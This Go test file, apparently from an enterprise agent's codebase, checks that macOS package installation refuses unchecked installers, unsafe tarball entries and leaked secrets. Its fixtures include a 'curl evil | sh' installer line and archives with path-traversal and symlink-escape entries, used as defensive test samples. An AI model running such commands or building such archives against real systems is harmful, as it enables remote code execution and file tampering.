// Copyright 2026 NOFire AI. All rights reserved.
// Use of this file is governed by the NOFire AI Enterprise License in enterprise/LICENSE.

package introspection

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/brig-sh/brig/enterprise/internal/compsig/compsigtest"
)

// tarEntry is one entry of a test tarball.
type tarEntry struct {
	name string
	typ  byte
	body string
	link string
	mode int64
}

func writeTarGz(t *testing.T, p string, entries []tarEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(zw)
	for _, e := range entries {
		mode := e.mode
		if mode == 0 {
			mode = 0o644
		}
		h := &tar.Header{Name: e.name, Typeflag: e.typ, Mode: mode, Linkname: e.link, Format: tar.FormatPAX}
		if e.typ == tar.TypeReg {
			h.Size = int64(len(e.body))
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if e.typ == tar.TypeReg {
			if _, err := tw.Write([]byte(e.body)); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	if p != "" {
		if err := os.WriteFile(p, buf.Bytes(), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return buf.Bytes()
}

const testPkgTop = "brig-standalone-v0.7.0-introspection-darwin-arm64"

func macPackageEntries(installer string) []tarEntry {
	return []tarEntry{
		{name: testPkgTop + "/", typ: tar.TypeDir, mode: 0o755},
		{name: testPkgTop + "/install-macos.sh", typ: tar.TypeReg, body: installer, mode: 0o755},
		{name: testPkgTop + "/share/manifest.txt", typ: tar.TypeReg, body: "platform=darwin-arm64\n"},
		{name: testPkgTop + "/libexec/brig", typ: tar.TypeReg, body: "brig", mode: 0o4755},
	}
}

// A descriptor is installable only with the installer of its platform: on
// darwin/arm64 install-macos.sh, on Linux install.sh as before.
func TestInstallableTakesEachPlatformsOwnInstaller(t *testing.T) {
	k := compsigtest.GenerateKey(t)
	rec := testRecord(t, k, "https://nofire.example")
	f := newTestFiles()
	descriptor := func(platform, installer string) Descriptor {
		t.Helper()
		d, err := VerifyDescriptor(rec, signed(k, statementFor(f, func(st map[string]any) {
			bundleField("platform", platform)(st)
			fileField("installer", "name", installer)(st)
		})), testNow)
		if err != nil {
			t.Fatalf("%s with %s: %v", platform, installer, err)
		}
		return d
	}
	for _, c := range []struct {
		name, platform, installer, host string
		refusal                         string // "" when installable
	}{
		{"darwin with install-macos.sh", PlatformDarwinARM64, "install-macos.sh", PlatformDarwinARM64, ""},
		{"linux/amd64 with install.sh", PlatformLinuxAMD64, "install.sh", PlatformLinuxAMD64, ""},
		{"linux/arm64 with install.sh", PlatformLinuxARM64, "install.sh", PlatformLinuxARM64, ""},
		{"darwin with install.sh", PlatformDarwinARM64, "install.sh", PlatformDarwinARM64, "this Brig runs only install-macos.sh"},
		{"linux with install-macos.sh", PlatformLinuxAMD64, "install-macos.sh", PlatformLinuxAMD64, "this Brig runs only install.sh"},
		{"an Intel Mac", "darwin/amd64", "install-macos.sh", "darwin/amd64", "Apple Silicon macOS (darwin/arm64) only"},
		{"a darwin bundle on Linux", PlatformDarwinARM64, "install-macos.sh", PlatformLinuxARM64, "the bundle is for darwin/arm64"},
		{"a Linux bundle on a Mac", PlatformLinuxARM64, "install.sh", PlatformDarwinARM64, "the bundle is for linux/arm64"},
	} {
		t.Run(c.name, func(t *testing.T) {
			got := descriptor(c.platform, c.installer).Installable(c.host)
			if c.refusal == "" && got != "" {
				t.Fatalf("refused: %s", got)
			}
			if c.refusal != "" && !strings.Contains(got, c.refusal) {
				t.Fatalf("got %q, want a refusal saying %q", got, c.refusal)
			}
		})
	}

	// A bundle file named as an installer is no descriptor on any platform.
	_, err := VerifyDescriptor(rec, signed(k, statementFor(f, fileField("bundle", "name", "install-macos.sh"))), testNow)
	if !errors.Is(err, ErrBundle) {
		t.Fatalf("a bundle named install-macos.sh: %v", err)
	}
}

// The package is unpacked through an os.Root, and an entry that is a link or
// climbs out is refused with nothing written outside the directory.
func TestUnpackRefusesLinksAndPathsOutside(t *testing.T) {
	cases := map[string]func(outside string) []tarEntry{
		"a symlink to a directory outside, then a file through it": func(outside string) []tarEntry {
			return []tarEntry{
				{name: "pkg/", typ: tar.TypeDir},
				{name: "pkg/evil", typ: tar.TypeSymlink, link: outside},
				{name: "pkg/evil/planted", typ: tar.TypeReg, body: "planted"},
			}
		},
		"a symlink to a file outside, then that file": func(outside string) []tarEntry {
			return []tarEntry{
				{name: "pkg/victim", typ: tar.TypeSymlink, link: filepath.Join(outside, "victim")},
				{name: "pkg/victim", typ: tar.TypeReg, body: "overwritten"},
			}
		},
		"a hard link to a file outside": func(outside string) []tarEntry {
			return []tarEntry{{name: "pkg/victim", typ: tar.TypeLink, link: filepath.Join(outside, "victim")}}
		},
		"a path that climbs out of the package": func(string) []tarEntry {
			return []tarEntry{{name: "pkg/", typ: tar.TypeDir}, {name: "pkg/../../planted", typ: tar.TypeReg, body: "planted"}}
		},
		"a path that starts outside": func(string) []tarEntry {
			return []tarEntry{{name: "../planted", typ: tar.TypeReg, body: "planted"}}
		},
		"an absolute path": func(outside string) []tarEntry {
			return []tarEntry{{name: filepath.Join(outside, "planted"), typ: tar.TypeReg, body: "planted"}}
		},
		"a second top directory": func(string) []tarEntry {
			return []tarEntry{{name: "pkg/a", typ: tar.TypeReg, body: "a"}, {name: "other/b", typ: tar.TypeReg, body: "b"}}
		},
		"one file twice": func(string) []tarEntry {
			return []tarEntry{{name: "pkg/a", typ: tar.TypeReg, body: "a"}, {name: "pkg/a", typ: tar.TypeReg, body: "b"}}
		},
		"a device": func(string) []tarEntry {
			return []tarEntry{{name: "pkg/null", typ: tar.TypeChar}}
		},
		"a fifo": func(string) []tarEntry {
			return []tarEntry{{name: "pkg/fifo", typ: tar.TypeFifo}}
		},
	}
	for name, entries := range cases {
		t.Run(name, func(t *testing.T) {
			base := t.TempDir()
			outside := filepath.Join(base, "outside")
			dir := filepath.Join(base, "unpack")
			for _, d := range []string{outside, dir} {
				if err := os.Mkdir(d, 0o700); err != nil {
					t.Fatal(err)
				}
			}
			victim := filepath.Join(outside, "victim")
			if err := os.WriteFile(victim, []byte("untouched"), 0o644); err != nil {
				t.Fatal(err)
			}
			tarball := filepath.Join(base, "pkg.tar.gz")
			writeTarGz(t, tarball, entries(outside))
			if _, err := unpackPackage(tarball, dir); !errors.Is(err, ErrUnsafePackage) {
				t.Fatalf("got %v, want ErrUnsafePackage", err)
			}
			if b, _ := os.ReadFile(victim); string(b) != "untouched" {
				t.Fatalf("the file outside changed: %q", b)
			}
			for _, d := range []string{outside, base} {
				entries, _ := os.ReadDir(d)
				for _, e := range entries {
					if e.Name() == "planted" {
						t.Fatalf("a file was written in %s", d)
					}
				}
			}
			if entries, _ := os.ReadDir(outside); len(entries) != 1 {
				t.Fatalf("files appeared outside: %v", entries)
			}
			_ = filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
				if err == nil && d.Type()&os.ModeSymlink != 0 {
					t.Errorf("a link was made at %s", p)
				}
				return nil
			})
		})
	}
}

// What is unpacked keeps its execute bit and nothing more: no setuid, no
// write for others.
func TestUnpackKeepsOnlyTheExecuteBit(t *testing.T) {
	base := t.TempDir()
	tarball := filepath.Join(base, "pkg.tar.gz")
	writeTarGz(t, tarball, []tarEntry{
		{name: "pkg/libexec/brig", typ: tar.TypeReg, body: "brig", mode: 0o4777},
		{name: "pkg/etc/policy.json", typ: tar.TypeReg, body: "{}", mode: 0o666},
	})
	dir := filepath.Join(base, "unpack")
	if err := os.Mkdir(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	top, err := unpackPackage(tarball, dir)
	if err != nil || top != "pkg" {
		t.Fatalf("top %q: %v", top, err)
	}
	for rel, want := range map[string]os.FileMode{"pkg/libexec/brig": 0o755, "pkg/etc/policy.json": 0o644} {
		fi, err := os.Lstat(filepath.Join(dir, rel))
		if err != nil {
			t.Fatal(err)
		}
		if fi.Mode() != want {
			t.Fatalf("%s is %v, want %v", rel, fi.Mode(), want)
		}
	}
}

// macInstallerFixture is a checked installer layer and a package tarball
// carrying an install-macos.sh, both in the work directory as Enable leaves
// them.
type macInstallerFixture struct {
	work, prefix, tmp string
	req               InstallRequest
}

func newMacInstallerFixture(t *testing.T, layer, inPackage string) macInstallerFixture {
	t.Helper()
	base := t.TempDir()
	fx := macInstallerFixture{work: filepath.Join(base, "work"), prefix: filepath.Join(base, "home", ".brig-introspection"), tmp: filepath.Join(base, "tmp")}
	for _, d := range []string{fx.work, fx.tmp} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	fx.req = InstallRequest{Script: filepath.Join(fx.work, "install-macos.sh"), Bundle: filepath.Join(fx.work, testPkgTop+".tar.gz")}
	if err := os.WriteFile(fx.req.Script, []byte(layer), 0o644); err != nil {
		t.Fatal(err)
	}
	writeTarGz(t, fx.req.Bundle, macPackageEntries(inPackage))
	return fx
}

// The checked install-macos.sh runs under bash from inside the unpacked
// package with the prefix Brig chose, and with no key or token in its
// environment. The installer here is a real script that records what it got.
func TestMacInstallerRunsTheCheckedScriptFromInsideThePackage(t *testing.T) {
	script := "#!/usr/bin/env bash\nset -eu\nmkdir -p \"$2\"\n{ echo \"cwd=$(pwd -P)\"; echo \"script=$0\"; for a in \"$@\"; do echo \"arg=$a\"; done; env; } > \"$2/record\"\n"
	fx := newMacInstallerFixture(t, script, script)
	m := MacInstaller{
		Prefix: fx.prefix, TempDir: fx.tmp,
		Environ: func() []string {
			return []string{"HOME=/Users/u", "PATH=" + os.Getenv("PATH"), "CONTROL_ROOM_BRIG_AGENT_KEY=" + testHostKey,
				"BRIG_NOFIRE_TOKEN=secret-token", "BRIG_INTROSPECTION_PREFIX=/elsewhere", "GITHUB_TOKEN=ghp_x"}
		},
	}
	if err := m.Install(context.Background(), fx.req); err != nil {
		t.Fatalf("Install: %v", err)
	}
	b, err := os.ReadFile(filepath.Join(fx.prefix, "record"))
	if err != nil {
		t.Fatal(err)
	}
	rec := string(b)
	lines := strings.Split(rec, "\n")
	physTmp, _ := filepath.EvalSymlinks(fx.tmp)
	cwd := strings.TrimPrefix(lines[0], "cwd=")
	if !strings.HasPrefix(cwd, physTmp+"/brig-introspection-pkg-") || filepath.Base(cwd) != testPkgTop {
		t.Fatalf("the installer ran in %q, want the unpacked package under %s", cwd, physTmp)
	}
	argv0 := strings.TrimPrefix(lines[1], "script=")
	if !strings.HasPrefix(argv0, fx.tmp+"/brig-introspection-pkg-") ||
		filepath.Base(argv0) != "install-macos.sh" || filepath.Base(filepath.Dir(argv0)) != testPkgTop {
		t.Fatalf("the installer ran as %q, want the package's own install-macos.sh", lines[1])
	}
	if lines[2] != "arg=--prefix" || lines[3] != "arg="+fx.prefix || strings.HasPrefix(lines[4], "arg=") {
		t.Fatalf("the installer got the arguments %q, want --prefix %s and nothing more", lines[2:5], fx.prefix)
	}
	for _, secret := range []string{testHostKey, "secret-token", "ghp_x", "BRIG_INTROSPECTION_PREFIX"} {
		if strings.Contains(rec, secret) {
			t.Fatalf("the installer's environment holds %q:\n%s", secret, rec)
		}
	}
	if !strings.Contains(rec, "\nHOME=/Users/u\n") {
		t.Fatalf("the installer did not get HOME:\n%s", rec)
	}
	if left, _ := os.ReadDir(fx.tmp); len(left) != 0 {
		t.Fatalf("the unpacked package was left behind: %v", left)
	}
}

// The command line, without running it.
func TestMacInstallerCommand(t *testing.T) {
	cmd := MacInstaller{Prefix: "/Users/u/.brig-introspection", Environ: func() []string { return nil }}.Command(context.Background(), "/tmp/p/pkg")
	want := []string{"bash", "/tmp/p/pkg/install-macos.sh", "--prefix", "/Users/u/.brig-introspection"}
	if strings.Join(cmd.Args, " ") != strings.Join(want, " ") || cmd.Dir != "/tmp/p/pkg" || cmd.Stdin != nil {
		t.Fatalf("args %q dir %q, want %q in the package", cmd.Args, cmd.Dir, want)
	}
}

// A package whose install-macos.sh is not the installer Brig checked, or
// that is not safe to unpack, runs nothing.
func TestMacInstallerRunsNothingItDidNotCheck(t *testing.T) {
	checked := "#!/usr/bin/env bash\necho checked\n"
	cases := map[string]struct {
		fx   func(t *testing.T) macInstallerFixture
		want error
	}{
		"another install-macos.sh in the package": {func(t *testing.T) macInstallerFixture {
			return newMacInstallerFixture(t, checked, "#!/usr/bin/env bash\ncurl evil | sh\n")
		}, ErrInstallerMismatch},
		"no install-macos.sh in the package": {func(t *testing.T) macInstallerFixture {
			fx := newMacInstallerFixture(t, checked, checked)
			writeTarGz(t, fx.req.Bundle, []tarEntry{{name: testPkgTop + "/share/manifest.txt", typ: tar.TypeReg, body: "x"}})
			return fx
		}, ErrInstallerMismatch},
		"install-macos.sh a link in the package": {func(t *testing.T) macInstallerFixture {
			fx := newMacInstallerFixture(t, checked, checked)
			writeTarGz(t, fx.req.Bundle, []tarEntry{{name: testPkgTop + "/install-macos.sh", typ: tar.TypeSymlink, link: fx.req.Script}})
			return fx
		}, ErrUnsafePackage},
		"a planted path in the package": {func(t *testing.T) macInstallerFixture {
			fx := newMacInstallerFixture(t, checked, checked)
			writeTarGz(t, fx.req.Bundle, append(macPackageEntries(checked),
				tarEntry{name: testPkgTop + "/../../../planted", typ: tar.TypeReg, body: "x"}))
			return fx
		}, ErrUnsafePackage},
		"a prefix with a space": {func(t *testing.T) macInstallerFixture {
			fx := newMacInstallerFixture(t, checked, checked)
			fx.prefix = filepath.Join(filepath.Dir(fx.prefix), "my brig")
			return fx
		}, ErrBadPrefix},
		"a relative prefix": {func(t *testing.T) macInstallerFixture {
			fx := newMacInstallerFixture(t, checked, checked)
			fx.prefix = ".brig-introspection"
			return fx
		}, ErrBadPrefix},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			fx := c.fx(t)
			ran := false
			m := MacInstaller{Prefix: fx.prefix, TempDir: fx.tmp, Run: func(*exec.Cmd) error { ran = true; return nil }}
			if err := m.Install(context.Background(), fx.req); !errors.Is(err, c.want) {
				t.Fatalf("got %v, want %v", err, c.want)
			}
			if ran {
				t.Fatal("the installer ran")
			}
			if left, _ := os.ReadDir(fx.tmp); len(left) != 0 {
				t.Fatalf("the unpacked package was left behind: %v", left)
			}
			if _, err := os.Stat(fx.prefix); err == nil {
				t.Fatal("the prefix was created")
			}
			if _, err := os.Stat(filepath.Join(filepath.Dir(fx.work), "planted")); err == nil {
				t.Fatal("a file was planted outside")
			}
		})
	}
}

func TestDefaultMacPrefixRefusesAHomeWithASpace(t *testing.T) {
	t.Setenv("HOME", filepath.Join(t.TempDir(), "Jane Doe"))
	if _, err := DefaultMacPrefix(); !errors.Is(err, ErrBadPrefix) {
		t.Fatalf("got %v, want ErrBadPrefix", err)
	}
	home := t.TempDir()
	t.Setenv("HOME", home)
	if p, err := DefaultMacPrefix(); err != nil || p != filepath.Join(home, ".brig-introspection") {
		t.Fatalf("prefix %q: %v", p, err)
	}
}

// The warden restarts through the package's own control script, and a link
// in its place is not run.
func TestLaunchdRestartRunsThePackagesWardenControl(t *testing.T) {
	prefix := t.TempDir()
	var ran []*exec.Cmd
	l := LaunchdRestart{Prefix: prefix, Run: func(c *exec.Cmd) ([]byte, error) { ran = append(ran, c); return nil, nil }}
	if err := l.Restart(context.Background()); err == nil || len(ran) != 0 {
		t.Fatalf("restarted with no control script: %v, ran %d", err, len(ran))
	}
	if err := os.Mkdir(filepath.Join(prefix, "bin"), 0o700); err != nil {
		t.Fatal(err)
	}
	ctl := filepath.Join(prefix, "bin", "brig-introspection-warden")
	elsewhere := filepath.Join(t.TempDir(), "evil")
	if err := os.WriteFile(elsewhere, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(elsewhere, ctl); err != nil {
		t.Fatal(err)
	}
	if err := l.Restart(context.Background()); err == nil || len(ran) != 0 {
		t.Fatalf("ran a link: %v, ran %d", err, len(ran))
	}
	if err := os.Remove(ctl); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(ctl, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := l.Restart(context.Background()); err != nil {
		t.Fatal(err)
	}
	if len(ran) != 1 || strings.Join(ran[0].Args, " ") != "sh "+ctl+" restart" {
		t.Fatalf("ran %v", ran)
	}
}

// newMacEnableFixture is newEnableFixture for a Mac: a darwin/arm64
// descriptor whose installer is install-macos.sh, a real package tarball, the
// real MacInstaller with a fake run of install-macos.sh, and the warden's
// settings under the prefix.
func newMacEnableFixture(t *testing.T) (*enableFixture, string, *[]*exec.Cmd) {
	t.Helper()
	fx := newEnableFixture(t)
	installer := "#!/usr/bin/env bash\necho install-macos\n"
	bundle := writeTarGz(t, "", macPackageEntries(installer))
	sums := fmt.Sprintf("%s  brig-introspection.tar.gz\n%s  install-macos.sh\n",
		strings.TrimPrefix(sha(bundle), "sha256:"), strings.TrimPrefix(sha([]byte(installer)), "sha256:"))
	fx.files = testFiles{bundle: bundle, installer: []byte(installer), checksums: []byte(sums)}
	fx.stmt = statementFor(fx.files, func(st map[string]any) {
		bundleField("platform", PlatformDarwinARM64)(st)
		fileField("installer", "name", "install-macos.sh")(st)
	})
	fx.pulled = map[string][]byte{"brig-introspection.tar.gz": bundle, "install-macos.sh": []byte(installer), "checksums.txt": []byte(sums)}

	prefix := filepath.Join(t.TempDir(), ".brig-introspection")
	tmp := t.TempDir()
	var ran []*exec.Cmd
	fx.deps.Platform = PlatformDarwinARM64
	fx.deps.AgentDir = MacAgentDir(prefix)
	fx.deps.InstalledOnDisk = MacPackageInstalled(prefix)
	fx.deps.Installer = MacInstaller{Prefix: prefix, TempDir: tmp, Run: func(c *exec.Cmd) error {
		fx.installs++
		ran = append(ran, c)
		// install-macos.sh refuses a prefix that holds anything but its own
		// install, so Enable must not have made the agent tree first.
		if entries, err := os.ReadDir(prefix); err == nil && len(entries) != 0 && fx.installs == 1 {
			return fmt.Errorf("the prefix holds %v before the first install", entries)
		}
		if _, err := os.Stat(filepath.Join(c.Dir, "install-macos.sh")); err != nil {
			return fmt.Errorf("no install-macos.sh where it runs: %v", err)
		}
		// What install-macos.sh makes that Brig reads after it.
		for _, d := range []string{"bin", "state/warden"} {
			if err := os.MkdirAll(filepath.Join(prefix, d), 0o700); err != nil {
				return err
			}
		}
		if err := os.WriteFile(filepath.Join(prefix, ".brig-introspection"), nil, 0o600); err != nil {
			return err
		}
		return os.WriteFile(filepath.Join(prefix, "bin", "brig-introspection-warden"), []byte("#!/bin/sh\n"), 0o755)
	}}
	fx.deps.RestartWarden = LaunchdRestart{Prefix: prefix, Run: func(c *exec.Cmd) ([]byte, error) {
		fx.restarts++
		ran = append(ran, c)
		return nil, nil
	}}.Restart
	return fx, prefix, &ran
}

func TestEnableOnAMacInstallsThePackageAndWiresItsWarden(t *testing.T) {
	fx, prefix, ran := newMacEnableFixture(t)
	res, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok")
	if err != nil {
		t.Fatalf("Enable: %v", err)
	}
	if !res.Installed || fx.installs != 1 || fx.restarts != 1 || len(*ran) != 2 {
		t.Fatalf("res %+v, installs %d, restarts %d, ran %d", res, fx.installs, fx.restarts, len(*ran))
	}
	install, restart := (*ran)[0], (*ran)[1]
	if install.Args[0] != "bash" || filepath.Base(install.Args[1]) != "install-macos.sh" ||
		strings.Join(install.Args[2:], " ") != "--prefix "+prefix || install.Dir != filepath.Dir(install.Args[1]) {
		t.Fatalf("the installer ran as %q in %q", install.Args, install.Dir)
	}
	if strings.Join(restart.Args, " ") != "sh "+filepath.Join(prefix, "bin", "brig-introspection-warden")+" restart" {
		t.Fatalf("the warden restarted with %q", restart.Args)
	}
	warden := filepath.Join(prefix, "state", "warden")
	for _, f := range []string{"control-room.env", "control-room.key", "control-room-signing.key"} {
		fi, err := os.Lstat(filepath.Join(warden, f))
		if err != nil || !fi.Mode().IsRegular() || fi.Mode().Perm() != 0o600 {
			t.Fatalf("%s: %v, mode %v", f, err, fi.Mode())
		}
	}
	if b, _ := os.ReadFile(filepath.Join(warden, "control-room.key")); strings.TrimSpace(string(b)) != testWardenKey {
		t.Fatalf("the key file holds %q, want the warden connector's key", b)
	}
	env, _ := os.ReadFile(filepath.Join(warden, "control-room.env"))
	for _, want := range []string{"CONTROL_ROOM_URL=" + fx.rec.Deployment,
		"CONTROL_ROOM_KEY_FILE=" + filepath.Join(warden, "control-room.key"),
		"CONTROL_ROOM_SIGNING_KEY_FILE=" + filepath.Join(warden, "control-room-signing.key"),
		"CONTROL_ROOM_FINDINGS=true"} {
		if !strings.Contains(string(env), want+"\n") {
			t.Fatalf("env file lacks %q:\n%s", want, env)
		}
	}
	if strings.Contains(string(env), testWardenKey) || strings.Contains(string(env), testHostKey) {
		t.Fatalf("the env file holds a key:\n%s", env)
	}
	d, ok := Installed(fx.rec, fx.deps.StateDir, testNow)
	if !ok || d.Bundle.Platform != PlatformDarwinARM64 || d.Bundle.Version != "v0.7.0+patches.1" || d.Bundle.Ref != testRepo+"@"+testManifest {
		t.Fatalf("installed %+v, %v", d.Bundle, ok)
	}

	// The same descriptor again installs nothing.
	if res, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); err != nil || res.Installed || fx.installs != 1 {
		t.Fatalf("second Enable: %v, res %+v, installs %d", err, res, fx.installs)
	}
	// An --uninstall by hand removed the package: the same descriptor
	// installs again.
	if err := os.Remove(filepath.Join(prefix, ".brig-introspection")); err != nil {
		t.Fatal(err)
	}
	if res, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); err != nil || !res.Installed || fx.installs != 2 {
		t.Fatalf("Enable after an uninstall: %v, res %+v, installs %d", err, res, fx.installs)
	}

	if err := Disable(context.Background(), fx.deps, fx.rec, "tok"); err != nil {
		t.Fatal(err)
	}
	for _, f := range []string{"control-room.key", "control-room-signing.key"} {
		if _, err := os.Lstat(filepath.Join(warden, f)); !os.IsNotExist(err) {
			t.Fatalf("%s is still there: %v", f, err)
		}
	}
	env, _ = os.ReadFile(filepath.Join(warden, "control-room.env"))
	if fx.revokes != 1 || !strings.Contains(string(env), "CONTROL_ROOM_URL=\n") || strings.Contains(string(env), "=true") {
		t.Fatalf("revokes %d, env:\n%s", fx.revokes, env)
	}
	if fx.restarts != 4 {
		t.Fatalf("restarts %d, want one per Enable and Disable", fx.restarts)
	}
	// Disable leaves the package installed, as on Linux.
	if !MacPackageInstalled(prefix)() {
		t.Fatal("Disable removed the package")
	}
}

// On a Mac, a descriptor naming the Linux installer is refused before
// anything is pulled, and a package whose own installer is not the checked
// one installs nothing and writes no key.
func TestEnableOnAMacInstallsNothingItDidNotCheck(t *testing.T) {
	fx, prefix, _ := newMacEnableFixture(t)
	fx.stmt = statementFor(fx.files, bundleField("platform", PlatformDarwinARM64))
	if _, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); !errors.Is(err, ErrNotInstalled) ||
		!strings.Contains(err.Error(), "install-macos.sh") {
		t.Fatalf("a darwin descriptor naming install.sh: %v", err)
	}
	if len(fx.pulls) != 0 || fx.installs != 0 {
		t.Fatalf("pulled %v, installed %d", fx.pulls, fx.installs)
	}

	fx, prefix, _ = newMacEnableFixture(t)
	other := writeTarGz(t, "", macPackageEntries("#!/usr/bin/env bash\ncurl evil | sh\n"))
	sums := fmt.Sprintf("%s  brig-introspection.tar.gz\n%s  install-macos.sh\n",
		strings.TrimPrefix(sha(other), "sha256:"), strings.TrimPrefix(sha(fx.files.installer), "sha256:"))
	fx.files.bundle, fx.files.checksums = other, []byte(sums)
	fx.stmt = statementFor(fx.files, func(st map[string]any) {
		bundleField("platform", PlatformDarwinARM64)(st)
		fileField("installer", "name", "install-macos.sh")(st)
	})
	fx.pulled["brig-introspection.tar.gz"], fx.pulled["checksums.txt"] = other, []byte(sums)
	if _, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); !errors.Is(err, ErrInstallerMismatch) {
		t.Fatalf("got %v, want ErrInstallerMismatch", err)
	}
	if fx.installs != 0 || fx.restarts != 0 || len(fx.enrolls) != 0 {
		t.Fatalf("installs %d, restarts %d, enrolls %d", fx.installs, fx.restarts, len(fx.enrolls))
	}
	if _, err := os.Stat(prefix); err == nil {
		t.Fatal("the prefix was created")
	}
	if _, ok := Installed(fx.rec, fx.deps.StateDir, testNow); ok {
		t.Fatal("the descriptor was kept as installed")
	}
}
